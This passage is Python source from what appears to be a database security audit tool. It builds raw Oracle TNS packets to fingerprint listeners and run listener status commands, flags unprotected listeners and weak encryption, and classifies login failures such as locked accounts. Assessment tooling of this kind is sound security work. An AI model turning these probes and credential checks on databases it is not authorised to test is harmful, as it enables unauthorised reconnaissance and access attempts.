"""Oracle Database client helpers used by the Oracle audit stage."""

from __future__ import annotations

import codecs
import re
import shlex
import socket
import ssl
import struct
import time
import uuid
from collections.abc import Callable, Iterator, Mapping
from dataclasses import dataclass
from typing import Any

from ..discovery_containers import DiskContainer
from ..discovery_mapping import DiskObjectStore
from ..discovery_spool import SpoolingValues
from ..discovery_text import _Value
from ..discovery_values import DiskBackedText
from ..scheduler import NestedSchedulerCancelled
from .oracle_stream import LongFetch, LongStreamError, StreamedLongValue, connect_tracked, connection_state
from .tls_cache import shared_client_ssl_context


class OracleDependencyError(RuntimeError):
    """Raised when python-oracledb is unavailable at runtime."""


class OracleClientError(RuntimeError):
    """Base normalized Oracle client error."""


class OracleReadBudgetError(OracleClientError):
    """A streaming discovery query exhausted its content or time budget."""


class OracleAuthError(OracleClientError):
    """Normalized Oracle authentication/authorization error."""


class OracleAccountLockedError(OracleAuthError):
    """Oracle account is locked."""


class OracleAccountExpiredError(OracleAuthError):
    """Oracle account password is expired."""


class OracleServiceError(OracleClientError):
    """Oracle listener/service/SID error."""


class OracleNotOracleError(OracleClientError):
    """Endpoint does not look like Oracle/TNS."""


class OracleTnsError(OracleClientError):
    """Oracle TNS listener command failed."""


def oracle_read_denied(error: BaseException | str) -> bool:
    """A SQL privilege refusal, not a transport or object-existence guess."""
    code = getattr(error, "code", None)
    args = getattr(error, "args", ())
    if code is None and args:
        code = getattr(args[0], "code", None)
    text = str(error).strip()
    return code == 1031 or "ORA-01031" in text.upper() or text.casefold() == "insufficient privileges"


@dataclass(frozen=True)
class OracleConnectConfig:
    host: str
    port: int
    service: str | None = None
    sid: str | None = None
    protocol: str = "tcp"
    wallet: str | None = None
    ssl_server_dn: str | None = None
    insecure: bool = False


_TNS_TYPE_CONNECT = 1
_TNS_TYPE_ACCEPT = 2
_TNS_TYPE_REFUSE = 4
_TNS_TYPE_DATA = 6
_TNS_CONNECT_OFFSET = 58
_WEAK_NNE_TOKENS = ("DES", "3DES", "RC4", "MD5", "NULL")
_ORACLE_IDENT_RE = re.compile(r"^[A-Za-z][A-Za-z0-9_$#]*$")


def _oracle_sql_identifier(raw: str) -> str | None:
    value = str(raw or "").strip()
    if not value:
        return None
    if value.startswith('"') or value.endswith('"'):
        if len(value) < 2 or not (value.startswith('"') and value.endswith('"')):
            return None
        inner = value[1:-1].replace('""', '"')
        return '"' + inner.replace('"', '""') + '"' if inner else None
    if not _ORACLE_IDENT_RE.fullmatch(value):
        return None
    return value.upper()


def _load_oracledb() -> Any:
    try:
        import oracledb
    except ModuleNotFoundError as exc:  # pragma: no cover - exercised through stage fallback/unit monkeypatches
        raise OracleDependencyError(
            "python-oracledb is required for oracle module; install redposture with dependencies"
        ) from exc
    return oracledb


def normalize_oracle_error(exc: BaseException | str | None) -> str:
    text = str(exc or "").strip()
    if not text:
        return "oracle operation failed"
    upper = text.upper()
    mapping = (
        ("ORA-01017", "invalid credentials"),
        ("ORA-28000", "account locked"),
        ("ORA-28001", "account expired"),
        ("ORA-28002", "password will expire soon"),
        ("ORA-12505", "listener does not know SID"),
        ("ORA-12514", "listener does not know service"),
        ("ORA-12526", "listener restricted/blocking new connections"),
        ("ORA-12527", "listener restricted/blocking new connections"),
        ("ORA-12528", "listener restricted/blocking new connections"),
        ("ORA-12541", "connection refused (listener is not available)"),
        ("ORA-12170", "connection timeout"),
        ("DPY-6005", "connection refused (listener is not available)"),
        ("DPY-6003", "connection timeout"),
        # python-oracledb defines DPY-4011 as a connection that was closed by
        # the database or the network.  It is transport evidence, not an
        # authentication verdict (and, on its own, not an Oracle fingerprint).
        ("DPY-4011", "database or network closed the connection"),
    )
    for needle, normalized in mapping:
        if needle in upper:
            return normalized
    lower = text.lower()
    if "timed out" in lower or "timeout" in lower:
        return "connection timeout"
    if "connection refused" in lower:
        return "connection refused (listener is not available)"
    return text


def classify_oracle_error(exc: BaseException | str | None) -> str:
    text = str(exc or "").upper()
    normalized = normalize_oracle_error(exc)
    if "ORA-28000" in text or normalized == "account locked":
        return "account_locked"
    if "ORA-28001" in text or normalized == "account expired":
        return "account_expired"
    if "ORA-01017" in text or "authentication" in normalized:
        return "invalid_credentials"
    if "ORA-12526" in text or "ORA-12527" in text or "ORA-12528" in text:
        return "listener_restricted"
    if "ORA-12505" in text or "ORA-12514" in text:
        return "service_unknown"
    if "ORA-12541" in text or "DPY-6005" in text:
        return "not_oracle"
    if "ORA-12170" in text or "DPY-6003" in text or "timeout" in normalized:
        return "fail"
    return "fail"


def _tns_header(packet_type: int, payload: bytes) -> bytes:
    length = len(payload) + 8
    return struct.pack(">HHBBH", length, 0, packet_type, 0, 0) + payload


def build_tns_connect_packet(connect_data: str) -> bytes:
    data = str(connect_data).encode("ascii", errors="ignore")
    payload = (
        struct.pack(
            ">HHHHHHHHHHIBBIIQQ",
            314,
            300,
            0x0C41,
            8192,
            32767,
            0x7F08,
            0,
            0x0100,
            len(data),
            _TNS_CONNECT_OFFSET,
            512,
            0x41,
            0x41,
            0,
            0,
            0,
            0,
        )
        + data
    )
    return _tns_header(_TNS_TYPE_CONNECT, payload)


def tns_service_fingerprint(
    host: str,
    port: int,
    *,
    service: str | None = None,
    sid: str | None = None,
    timeout: float = 1.0,
    protocol: str = "tcp",
    insecure: bool = False,
) -> bool:
    """Bounded descriptor fingerprint, using the shared native/sync decisions."""
    from ..detection_io import run_sync

    return run_sync(
        _tns_service_fingerprint_steps(
            host, port, service=service, sid=sid, timeout=timeout, protocol=protocol, insecure=insecure
        )
    )


def _tns_service_fingerprint_steps(
    host: str,
    port: int,
    *,
    service: str | None = None,
    sid: str | None = None,
    timeout: float = 1.0,
    protocol: str = "tcp",
    insecure: bool = False,
) -> Any:
    """Bounded, unauthenticated TNS CONNECT probe before a full Oracle client.

    A foreign listener may hold a python-oracledb connection far beyond its
    configured timeout. Only a framed TNS accept/refuse/redirect proves that a
    full connection attempt is worth making.
    """
    from ..detection_io import DetectCall

    target = str(service or sid or "").strip()
    if (
        not target
        or len(target) > 128
        or any(character in target for character in "()\r\n\x00")
        or any(character in host for character in "()\r\n\x00")
    ):
        return False
    target_field = "SERVICE_NAME" if service else "SID"
    descriptor = (
        f"(DESCRIPTION=(ADDRESS=(PROTOCOL={protocol.upper()})(HOST={host})(PORT={int(port)}))"
        f"(CONNECT_DATA=({target_field}={target})))"
    )
    packet = build_tns_connect_packet(descriptor)
    deadline = time.monotonic() + max(0.1, float(timeout))
    raw_sock: socket.socket | None = None
    wrapped_sock: socket.socket | ssl.SSLSocket | None = None

    def read_exact(sock: socket.socket | ssl.SSLSocket, size: int) -> Any:
        result = bytearray()
        while len(result) < size:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                return None
            yield DetectCall(sock.settimeout, (remaining,), {})
            chunk = yield DetectCall(sock.recv, (size - len(result),), {})
            if not chunk:
                return None
            result.extend(chunk)
        return bytes(result)

    try:
        raw_sock = yield DetectCall(
            socket.create_connection, ((host, int(port)),), {"timeout": max(0.1, float(timeout))}
        )
        if protocol.lower() == "tcps":
            context = shared_client_ssl_context(insecure=insecure)
            wrapped_sock = yield DetectCall(context.wrap_socket, (raw_sock,), {"server_hostname": host})
        else:
            wrapped_sock = raw_sock
        assert wrapped_sock is not None
        yield DetectCall(wrapped_sock.settimeout, (max(0.1, deadline - time.monotonic()),), {})
        yield DetectCall(wrapped_sock.sendall, (packet,), {})
        header = yield from read_exact(wrapped_sock, 8)
        if header is None:
            return False
        length, _checksum, packet_type, reserved, _header_checksum = struct.unpack(">HHBBH", header)
        if (
            length < 10
            or length > 16384
            or reserved != 0
            or packet_type
            not in {
                _TNS_TYPE_ACCEPT,
                _TNS_TYPE_REFUSE,
                5,  # REDIRECT
            }
        ):
            return False
        body = yield from read_exact(wrapped_sock, length - 8)
        return body is not None
    except (OSError, ValueError, TimeoutError, ssl.SSLError):
        return False
    finally:
        if wrapped_sock is not None:
            close_quietly(wrapped_sock)
        elif raw_sock is not None:
            close_quietly(raw_sock)


def parse_tns_packet(packet: bytes) -> dict[str, Any]:
    if len(packet) < 8:
        raise OracleTnsError("truncated TNS packet header")
    length, checksum, packet_type, reserved, header_checksum = struct.unpack(">HHBBH", packet[:8])
    if length < 8:
        raise OracleTnsError("invalid TNS packet length")
    if len(packet) < length:
        raise OracleTnsError("truncated TNS packet body")
    payload = packet[8:length]
    text = payload.decode("latin-1", errors="ignore")
    printable = "".join(ch if ch == "\n" or 32 <= ord(ch) < 127 else "." for ch in text)
    return {
        "length": length,
        "checksum": checksum,
        "type": packet_type,
        "reserved": reserved,
        "header_checksum": header_checksum,
        "payload": payload,
        "text": text,
        "printable": printable,
    }


def _recv_tns_packets(sock: socket.socket, *, timeout: float) -> list[dict[str, Any]]:
    packets: list[dict[str, Any]] = []
    sock.settimeout(max(0.1, float(timeout)))
    while True:
        try:
            header = sock.recv(8)
            if not header:
                break
            while len(header) < 8:
                chunk = sock.recv(8 - len(header))
                if not chunk:
                    break
                header += chunk
            if len(header) < 8:
                break
            length = struct.unpack(">H", header[:2])[0]
            body = b""
            while len(body) < max(0, length - 8):
                chunk = sock.recv(length - 8 - len(body))
                if not chunk:
                    break
                body += chunk
            packets.append(parse_tns_packet(header + body))
        except TimeoutError:
            break
    return packets


def _extract_parenthesized_fields(text: str) -> dict[str, list[str]]:
    fields: dict[str, list[str]] = {}
    for key, value in re.findall(r"\(([A-Za-z0-9_$#.-]+)=([^()]*)\)", text):
        fields.setdefault(key.upper(), []).append(value)
    return fields


def _tns_clean_text(packets: list[dict[str, Any]]) -> str:
    raw = "\n".join(str(packet.get("text") or "") for packet in packets)
    return "".join(ch if ch in "\n\r\t" or 32 <= ord(ch) < 127 else "" for ch in raw)


def tns_listener_command(
    host: str,
    port: int,
    command: str,
    *,
    timeout: float = 1.0,
    protocol: str = "tcp",
    insecure: bool = False,
) -> dict[str, Any]:
    cmd = re.sub(r"[^A-Za-z0-9_]", "", str(command or "")).lower() or "status"
    connect_data = (
        f"(DESCRIPTION=(CONNECT_DATA=(CID=(PROGRAM=redposture)(HOST={host})(USER=redposture))"
        f"(COMMAND={cmd})(ARGUMENTS=64)(SERVICE={host}:{int(port)})(VERSION=185599488)))"
    )
    packet = build_tns_connect_packet(connect_data)
    raw_sock: socket.socket | None = None
    wrapped_sock: socket.socket | ssl.SSLSocket | None = None
    try:
        raw_sock = socket.create_connection((host, int(port)), timeout=max(0.1, float(timeout)))
        if str(protocol).lower() == "tcps":
            context = shared_client_ssl_context(insecure=insecure)
            wrapped_sock = context.wrap_socket(raw_sock, server_hostname=host)
        else:
            wrapped_sock = raw_sock
        wrapped_sock.sendall(packet)
        packets = _recv_tns_packets(wrapped_sock, timeout=timeout)
        text = _tns_clean_text(packets)
        fields = _extract_parenthesized_fields(text)
        protected = (
            "TNS-01169" in text
            or "ERR=1169" in text.upper()
            or "PASSWORD" in text.upper()
            and ("LISTENER" in text.upper() or "SECURITY" in text.upper())
        )
        restricted = any(
            token in text.upper()
            for token in (
                "TNS-01194",
                "(ERR=1194)",
                "(CODE=1194)",
                "TNS-12526",
                "TNS-12527",
                "TNS-12528",
                "ERR=12526",
                "ERR=12527",
                "ERR=12528",
            )
        )
        return {
            "command": cmd,
            "ok": bool(packets),
            "protocol": str(protocol).lower(),
            "packets": packets,
            "text": text,
            "fields": fields,
            "listener_password_protected": protected,
            "listener_restricted": restricted,
            "error": None if packets else "no listener response",
        }
    except Exception as exc:
        return {
            "command": cmd,
            "ok": False,
            "protocol": str(protocol).lower(),
            "packets": [],
            "text": "",
            "fields": {},
            "listener_password_protected": False,
            "listener_restricted": False,
            "error": normalize_oracle_error(exc),
        }
    finally:
        if wrapped_sock is not None and wrapped_sock is not raw_sock:
            close_quietly(wrapped_sock)
        elif raw_sock is not None:
            close_quietly(raw_sock)


def parse_listener_dump(status: dict[str, Any] | None, services: dict[str, Any] | None = None) -> dict[str, Any]:
    status = status or {}
    services = services or {}
    text = "\n".join(
        part
        for part in (
            str(status.get("text") or status.get("payload_text") or ""),
            str(services.get("text") or services.get("payload_text") or ""),
        )
        if part
    )
    fields = _extract_parenthesized_fields(text)
    service_names = sorted(
        set(
            fields.get("SERVICE_NAME", [])
            + fields.get("SERVICE", [])
            + re.findall(r'Service\s+"([^"]+)"', text, flags=re.IGNORECASE)
        )
    )
    sid_names = sorted(
        set(
            fields.get("SID", [])
            + fields.get("INSTANCE_NAME", [])
            + fields.get("INSTANCE", [])
            + re.findall(r'Instance\s+"([^"]+)"', text, flags=re.IGNORECASE)
        )
    )
    version_values = fields.get("VERSION", []) or [item for item in re.findall(r"TNSLSNR[^()\n]+Version[^()\n]+", text)]
    security_values = fields.get("SECURITY", [])
    endpoints = re.findall(r"\(ADDRESS=[^)]+\)\)", text)
    password_protected = bool(
        status.get("listener_password_protected")
        or services.get("listener_password_protected")
        or "TNS-01169" in text
        or "not recognized the password" in text.lower()
    )
    restricted = bool(
        status.get("listener_restricted")
        or services.get("listener_restricted")
        or any(
            token in text.upper()
            for token in ("TNS-01194", "(ERR=1194)", "(CODE=1194)", "TNS-12526", "TNS-12527", "TNS-12528")
        )
    )
    return {
        "ok": bool(status.get("ok") or services.get("ok")),
        "status_ok": bool(status.get("ok")),
        "services_ok": bool(services.get("ok")),
        "listener_password_protected": password_protected,
        "listener_restricted": restricted,
        "summary": {"password_protected": password_protected, "restricted": restricted},
        "security": security_values[0] if security_values else None,
        "version": version_values[0] if version_values else None,
        "services": service_names,
        "sids": sid_names,
        "endpoints": endpoints,
        "raw_status": status.get("text") or status.get("payload_text") or "",
        "raw_services": services.get("text") or services.get("payload_text") or "",
        "status_error": status.get("error"),
        "services_error": services.get("error"),
    }


def classify_nne_policy(
    *,
    tcp_available: bool | None = None,
    tcps_available: bool | None = None,
    banners: list[str] | None = None,
) -> dict[str, Any]:
    joined = "\n".join(str(item or "") for item in (banners or [])).upper()
    encrypted = "ENCRYPTION SERVICE" in joined and "INACTIVE" not in joined
    crypto = "CRYPTO-CHECKSUMMING" in joined or "CHECKSUM" in joined
    weak_tokens = [token for token in _WEAK_NNE_TOKENS if token in joined]
    # TCP versus TCPS describes the outer transport only.  Oracle Native
    # Network Encryption is negotiated inside ordinary SQL*Net/TCP, so a TCP
    # listener must never be labelled plaintext/weak without session evidence.
    if encrypted:
        status = "encrypted"
    elif tcps_available and not tcp_available:
        status = "tcps_only"
    else:
        status = "unknown"
    weak = bool(weak_tokens)
    weak_reasons = weak_tokens
    return {
        "status": status,
        "encrypted": encrypted,
        "crypto_checksum": crypto,
        "tcp_available": tcp_available,
        "tcps_available": tcps_available,
        "transport_observation": (
            "tcp_and_tcps"
            if tcp_available and tcps_available
            else "tcp_only"
            if tcp_available
            else "tcps_only"
            if tcps_available
            else "none"
        ),
        "weak": weak,
        "weak_reasons": weak_reasons,
        "reasons": weak_reasons,
        "banners": banners or [],
    }


def build_oracle_dsn(
    host: str,
    port: int,
    *,
    service: str | None = None,
    sid: str | None = None,
    protocol: str = "tcp",
) -> str:
    protocol_text = "tcps" if str(protocol).lower() == "tcps" else "tcp"
    target = str(service or sid or "").strip()
    if target:
        return f"(DESCRIPTION=(ADDRESS=(PROTOCOL={protocol_text})(HOST={host})(PORT={int(port)}))(CONNECT_DATA=({'SERVICE_NAME' if service else 'SID'}={target})))"
    return f"{host}:{int(port)}"


def _connect_kwargs(config: OracleConnectConfig) -> dict[str, Any]:
    kwargs: dict[str, Any] = {}
    if config.wallet:
        kwargs["config_dir"] = config.wallet
        kwargs["wallet_location"] = config.wallet
        kwargs["wallet_password"] = None
    if config.ssl_server_dn:
        kwargs["ssl_server_dn_match"] = not config.insecure
        kwargs["ssl_server_cert_dn"] = config.ssl_server_dn
    elif config.protocol == "tcps":
        kwargs["ssl_server_dn_match"] = not config.insecure
    return kwargs


def connect_oracle(
    config: OracleConnectConfig,
    *,
    username: str | None = None,
    password: str | None = None,
    mode: str | None = None,
    timeout: float = 1.0,
    driver: Any | None = None,
) -> Any:
    oracledb = driver or _load_oracledb()
    dsn = build_oracle_dsn(config.host, config.port, service=config.service, sid=config.sid, protocol=config.protocol)
    kwargs = _connect_kwargs(config)
    try:
        kwargs["tcp_connect_timeout"] = float(timeout)
    except Exception:
        pass
    if mode and str(mode).lower() == "sysdba":
        kwargs["mode"] = getattr(oracledb, "AUTH_MODE_SYSDBA", None)
    try:
        return connect_tracked(oracledb, user=username, password=password, dsn=dsn, **kwargs)
    except Exception as exc:
        kind = classify_oracle_error(exc)
        message = normalize_oracle_error(exc)
        if kind == "account_locked":
            raise OracleAccountLockedError(message) from exc
        if kind == "account_expired":
            raise OracleAccountExpiredError(message) from exc
        if kind == "invalid_credentials":
            raise OracleAuthError(message) from exc
        if kind in {"service_unknown", "listener_restricted"}:
            raise OracleServiceError(message) from exc
        raise OracleClientError(message) from exc


def json_safe(value: Any, *, bounded: bool = False, deadline: float | None = None) -> Any:
    if isinstance(value, (DiskBackedText, DiskContainer, SpoolingValues)):
        return value
    if bounded and isinstance(value, (Mapping, list, tuple)):

        def check() -> None:
            if deadline is not None and time.monotonic() >= deadline:
                raise OracleReadBudgetError("discover_time")

        store = DiskObjectStore(check=check)
        try:
            return store.import_value(value, scalar=_json_safe_scalar)
        finally:
            store.detach()
    if isinstance(value, dict):
        converted: dict[Any, Any] | None = None
        for key, item in value.items():
            safe_key = key if key is None or isinstance(key, (str, int, float, bool, DiskBackedText)) else str(key)
            safe_item = json_safe(item)
            if safe_key is key and safe_item is item:
                continue
            if converted is None:
                converted = dict(value)
            if safe_key is not key:
                del converted[key]
            converted[safe_key] = safe_item
        return value if converted is None else converted
    if isinstance(value, Mapping):
        return {key if isinstance(key, DiskBackedText) else str(key): json_safe(item) for key, item in value.items()}
    if isinstance(value, (list, tuple)):
        converted_items: list[Any] | None = None
        for index, item in enumerate(value):
            safe_item = json_safe(item)
            if safe_item is item:
                continue
            if converted_items is None:
                converted_items = list(value)
            converted_items[index] = safe_item
        return value if converted_items is None else converted_items
    return _json_safe_scalar(value)


def _json_safe_scalar(value: Any) -> Any:
    return value if value is None or isinstance(value, (str, int, float, bool)) else str(value)


def _rows_to_dicts(cursor: Any, rows: list[tuple[Any, ...]]) -> list[dict[str, Any]]:
    columns = [str(item[0]).lower() for item in getattr(cursor, "description", []) or []]
    result: list[dict[str, Any]] = []
    for row in rows:
        if columns:
            result.append({columns[idx]: json_safe(value) for idx, value in enumerate(row) if idx < len(columns)})
        else:
            result.append({str(idx): json_safe(value) for idx, value in enumerate(row)})
    return result


def oracle_connection_usable(connection: Any) -> bool:
    """Avoid native timeout access after a round-trip invalidated transport."""
    state = connection_state(connection)
    if state is not None and state.broken:
        return False
    check = getattr(connection, "is_healthy", None)
    if not callable(check):
        return True
    try:
        return bool(check())
    except Exception:
        return False


class OracleAuditClient:
    def __init__(self, connection: Any) -> None:
        self.connection = connection
        self.read_evidence: dict[str, dict[str, Any]] = {}
        self.password_hash_metadata: list[dict[str, Any]] = []

    def close(self) -> None:
        close = getattr(self.connection, "close", None)
        if callable(close):
            close()

    def query(
        self, sql: str, params: dict[str, Any] | None = None, *, limit: int | None = None
    ) -> list[dict[str, Any]]:
        cursor = self.connection.cursor()
        try:
            cursor.execute(sql, params or {})
            if limit is None:
                rows = cursor.fetchall()
            else:
                rows = cursor.fetchmany(int(limit))
            return _rows_to_dicts(cursor, list(rows or []))
        finally:
            close = getattr(cursor, "close", None)
            if callable(close):
                close()

    def _iter_query(
        self,
        sql: str,
        params: dict[str, Any] | None = None,
        *,
        remaining_bytes: Callable[[], int] | None = None,
        deadline: float | None = None,
        table_source: str | None = None,
    ) -> Iterator[dict[str, Any]]:
        cursor = self.connection.cursor()
        long_fetch: LongFetch | None = None
        state = connection_state(self.connection)

        def invoke(call: Callable[..., Any], *args: Any) -> Any:
            if deadline is not None and time.monotonic() >= deadline:
                raise OracleReadBudgetError("discover_time")
            previous = (
                getattr(self.connection, "call_timeout", None) if oracle_connection_usable(self.connection) else None
            )
            if deadline is not None and previous is not None:
                timeout_ms = max(1, int((deadline - time.monotonic()) * 1000))
                self.connection.call_timeout = min(previous, timeout_ms) if previous > 0 else timeout_ms
            try:
                result = call(*args)
            except Exception as exc:
                if deadline is not None and time.monotonic() >= deadline:
                    raise OracleReadBudgetError("discover_time") from exc
                raise
            finally:
                if deadline is not None and previous is not None and oracle_connection_usable(self.connection):
                    self.connection.call_timeout = previous
            if deadline is not None and time.monotonic() >= deadline:
                raise OracleReadBudgetError("discover_time")
            return result

        def read_lob(value: Any, available: int | None) -> str | DiskBackedText:
            size = int(invoke(value.size))
            if available is not None and size > available:
                raise OracleReadBudgetError("discover_max_bytes")
            scalar = _Value(65536)
            decoder = codecs.getincrementaldecoder("utf-8")("replace")
            offset = 1
            content_bytes = 0
            try:
                while offset <= size:
                    amount = min(65536, size - offset + 1)
                    try:
                        piece = invoke(value.read, offset, amount)
                    except UnicodeDecodeError as exc:
                        # LOB offsets count UCS-2 units. Complete a split
                        # surrogate instead of losing a supplementary character.
                        if not exc.encoding.lower().startswith("utf-16") or offset + amount > size:
                            raise
                        piece = invoke(value.read, offset, amount + 1)
                    if not isinstance(piece, (str, bytes)) or not piece:
                        raise OracleClientError("incomplete LOB read")
                    content_bytes += len(piece) if isinstance(piece, bytes) else len(piece.encode("utf-8"))
                    if available is not None and content_bytes > available:
                        raise OracleReadBudgetError("discover_max_bytes")
                    scalar.append(decoder.decode(piece) if isinstance(piece, bytes) else piece)
                    offset += len(piece) if isinstance(piece, bytes) else len(piece.encode("utf-16-le")) // 2
                scalar.append(decoder.decode(b"", final=True))
                return scalar.finish()
            finally:
                scalar.close()

        try:
            # Bound the driver's read-ahead while --discover scans large tables.
            streaming = remaining_bytes is not None or deadline is not None
            cursor.arraysize = 1 if streaming else 16
            cursor.prefetchrows = 0 if streaming else 2
            json_type = None
            long_types: tuple[Any, ...] = ()
            long_raw_type = None
            scalar_types: tuple[Any, ...] = ()
            if callable(getattr(cursor, "var", None)):
                driver = _load_oracledb()
                json_type = getattr(driver, "DB_TYPE_JSON", None)
                long_raw_type = getattr(driver, "DB_TYPE_LONG_RAW", None)
                long_types = tuple(
                    code
                    for name in ("DB_TYPE_LONG", "DB_TYPE_LONG_RAW")
                    if (code := getattr(driver, name, None)) is not None
                )
                scalar_types = tuple(
                    code
                    for name in (
                        "DB_TYPE_NUMBER",
                        "DB_TYPE_VARCHAR",
                        "DB_TYPE_NVARCHAR",
                        "DB_TYPE_CHAR",
                        "DB_TYPE_NCHAR",
                        "DB_TYPE_RAW",
                        "DB_TYPE_DATE",
                        "DB_TYPE_TIMESTAMP",
                        "DB_TYPE_TIMESTAMP_TZ",
                        "DB_TYPE_TIMESTAMP_LTZ",
                        "DB_TYPE_BINARY_FLOAT",
                        "DB_TYPE_BINARY_DOUBLE",
                        "DB_TYPE_BINARY_INTEGER",
                        "DB_TYPE_BOOLEAN",
                        "DB_TYPE_INTERVAL_DS",
                        "DB_TYPE_INTERVAL_YM",
                    )
                    if (code := getattr(driver, name, None)) is not None
                )
                lob_types = tuple(
                    code
                    for name in ("DB_TYPE_CLOB", "DB_TYPE_BLOB", "DB_TYPE_NCLOB")
                    if (code := getattr(driver, name, None)) is not None
                )

                def lob_locator(fetch_cursor: Any, metadata: Any) -> Any:
                    if streaming and metadata.type_code in long_types:

                        def convert(marker: Any) -> StreamedLongValue | None:
                            if long_fetch is None:
                                raise OracleClientError("untracked Oracle LONG stream")
                            return long_fetch.convert(marker)

                        return fetch_cursor.var(
                            metadata.type_code, arraysize=fetch_cursor.arraysize, outconverter=convert
                        )
                    if metadata.type_code in lob_types:
                        return fetch_cursor.var(metadata.type_code, arraysize=fetch_cursor.arraysize)
                    return None

                # Override eager/global LOB handlers only for this reader.
                cursor.outputtypehandler = lob_locator
            invoke(cursor.execute, sql, params or {})
            original_columns = list(cursor.description or ())
            order = list(range(len(original_columns)))
            kinds = [item[1] if len(item) > 1 else None for item in original_columns]
            native_json = {
                index for index, kind in enumerate(kinds) if streaming and json_type is not None and kind == json_type
            }
            if native_json and table_source is None:
                aliases = [item[0] for item in original_columns]
                if any(not isinstance(name, str) or not name for name in aliases) or len(
                    {name.lower() for name in aliases}
                ) != len(aliases):
                    raise OracleClientError("ambiguous Oracle native JSON query aliases")
            long_columns = [index for index, kind in enumerate(kinds) if kind in long_types]
            if streaming and long_columns:
                if len(long_columns) != 1:
                    raise OracleClientError("unsupported multiple LONG query layout")
                if state is None or state.transport is None:
                    raise OracleClientError("untracked Oracle LONG transport; bounded stream unavailable")
                if table_source is not None or native_json:
                    order = long_columns + [index for index in order if index not in long_columns]
                elif any(kind not in scalar_types for kind in kinds[: long_columns[0]]):
                    raise OracleClientError("unsupported complex column layout before Oracle LONG")
            json_columns: set[int] = set()
            if streaming and table_source is not None:
                json_columns = {index for index, original in enumerate(order) if original in native_json}
                if native_json or order != list(range(len(original_columns))):
                    projection = []
                    for index in order:
                        item = original_columns[index]
                        quoted = '"' + str(item[0]).replace('"', '""') + '"'
                        projection.append(
                            f"json_serialize({quoted} returning CLOB) as {quoted}" if index in native_json else quoted
                        )
                    invoke(cursor.execute, f"select {', '.join(projection)} from {table_source}", {})
            elif native_json:
                json_columns = {index for index, original in enumerate(order) if original in native_json}
                projection = []
                for index in order:
                    quoted = '"' + str(original_columns[index][0]).replace('"', '""') + '"'
                    expression = f"rp_ordered.{quoted}"
                    projection.append(
                        f"json_serialize({expression} returning CLOB) as {quoted}"
                        if index in native_json
                        else f"{expression} as {quoted}"
                    )
                # ROWNUM prevents merging the original ordered/limited result
                # into the projection. The outer order restores that exact
                # sequence while returning only the original named columns.
                ordinal = "RP_ORDER_" + uuid.uuid4().hex[:12]
                used = {str(item[0]).lower() for item in original_columns}
                while ordinal.lower() in used:
                    ordinal = "RP_ORDER_" + uuid.uuid4().hex[:12]
                projected_sql = (
                    f'select {", ".join(projection)} from (select rp_source.*, rownum as "{ordinal}" '
                    f'from (\n{sql}\n) rp_source) rp_ordered order by rp_ordered."{ordinal}"'
                )
                invoke(cursor.execute, projected_sql, params or {})
            if streaming and long_columns:
                long_fetch = LongFetch(
                    deadline=deadline,
                    scalar_prefix=order.index(long_columns[0]),
                    column_count=len(original_columns),
                    sdu=int(getattr(self.connection, "sdu", 8192)),
                )
            while True:
                if long_fetch is not None:
                    assert state is not None
                    with state.reading(long_fetch):
                        row = invoke(cursor.fetchone)
                else:
                    row = invoke(cursor.fetchone)
                if row is None:
                    break
                available = remaining_bytes() if remaining_bytes is not None else None
                converted = []
                for index, value in enumerate(row):
                    if isinstance(value, StreamedLongValue):
                        if available is not None and value.byte_length > available:
                            raise OracleReadBudgetError("discover_max_bytes")
                        value = value.text(binary=kinds[order[index]] == long_raw_type, deadline=deadline)
                    elif callable(getattr(value, "read", None)) and callable(getattr(value, "size", None)):
                        value = read_lob(value, available)
                    else:
                        value = json_safe(value, bounded=streaming, deadline=deadline)
                    if index in json_columns and isinstance(value, (str, DiskBackedText)):
                        from ..discovery_json import DiskJSONDocument

                        document = DiskJSONDocument(deadline=deadline)
                        try:
                            parts = value.iter_text_chunks() if isinstance(value, DiskBackedText) else (value,)
                            for part in parts:
                                if deadline is not None and time.monotonic() >= deadline:
                                    raise OracleReadBudgetError("discover_time")
                                document.feed(part.encode("utf-8"))
                            value = document.finish()
                        finally:
                            document.close()
                    if available is not None:
                        available -= (
                            value.byte_length
                            if isinstance(value, (DiskBackedText, DiskContainer))
                            else len(str(value).encode("utf-8"))
                        )
                        if available < 0:
                            raise OracleReadBudgetError("discover_max_bytes")
                    converted.append(value)
                if order != list(range(len(original_columns))):
                    restored = dict(zip(order, converted, strict=False))
                    yield {
                        str(item[0]).lower(): json_safe(restored[index])
                        for index, item in enumerate(original_columns)
                        if index in restored
                    }
                else:
                    yield _rows_to_dicts(cursor, [tuple(converted)])[0]
        except TimeoutError as exc:
            if str(exc) == "discover_time":
                raise OracleReadBudgetError("discover_time") from exc
            raise
        except LongStreamError as exc:
            raise OracleClientError(str(exc)) from exc
        finally:
            if long_fetch is not None:
                long_fetch.close()
            close = getattr(cursor, "close", None)
            if callable(close):
                previous = (
                    getattr(self.connection, "call_timeout", None)
                    if oracle_connection_usable(self.connection)
                    else None
                )
                if deadline is not None and previous is not None:
                    remaining_ms = max(1, int((deadline - time.monotonic()) * 1000))
                    self.connection.call_timeout = min(previous, remaining_ms) if previous > 0 else remaining_ms
                try:
                    close()
                finally:
                    if deadline is not None and previous is not None and oracle_connection_usable(self.connection):
                        self.connection.call_timeout = previous

    def iter_query_rows(
        self,
        sql: str,
        params: dict[str, Any] | None = None,
        *,
        remaining_bytes: Callable[[], int] | None = None,
        deadline: float | None = None,
    ) -> Iterator[dict[str, Any]]:
        """Read discovery SQL through EOF without changing its SQL or row order."""
        yield from self._iter_query(
            sql, params, remaining_bytes=remaining_bytes or (lambda: 2**63 - 1), deadline=deadline
        )

    def execute(self, sql: str, params: dict[str, Any] | None = None) -> dict[str, Any]:
        cursor = self.connection.cursor()
        try:
            cursor.execute(sql, params or {})
            commit = getattr(self.connection, "commit", None)
            if callable(commit):
                commit()
            return {"ok": True, "rowcount": getattr(cursor, "rowcount", None)}
        finally:
            close = getattr(cursor, "close", None)
            if callable(close):
                close()

    def server_banner(self) -> dict[str, Any]:
        # The authenticated driver handshake exposes the exact Database
        # release even when v$version is unavailable to a read-only account.
        # Marketing names (23ai / 26ai) and the listener's 23.0 are not patch
        # versions and cannot decide a CVE boundary.
        driver_version = getattr(self.connection, "version", None)
        version = (
            driver_version
            if isinstance(driver_version, str) and re.fullmatch(r"[0-9]+(?:\.[0-9]+){2,4}", driver_version)
            else None
        )
        rows: list[dict[str, Any]] = []
        for query in ("select banner_full from v$version", "select banner from v$version"):
            try:
                rows = self.query(query, limit=5)
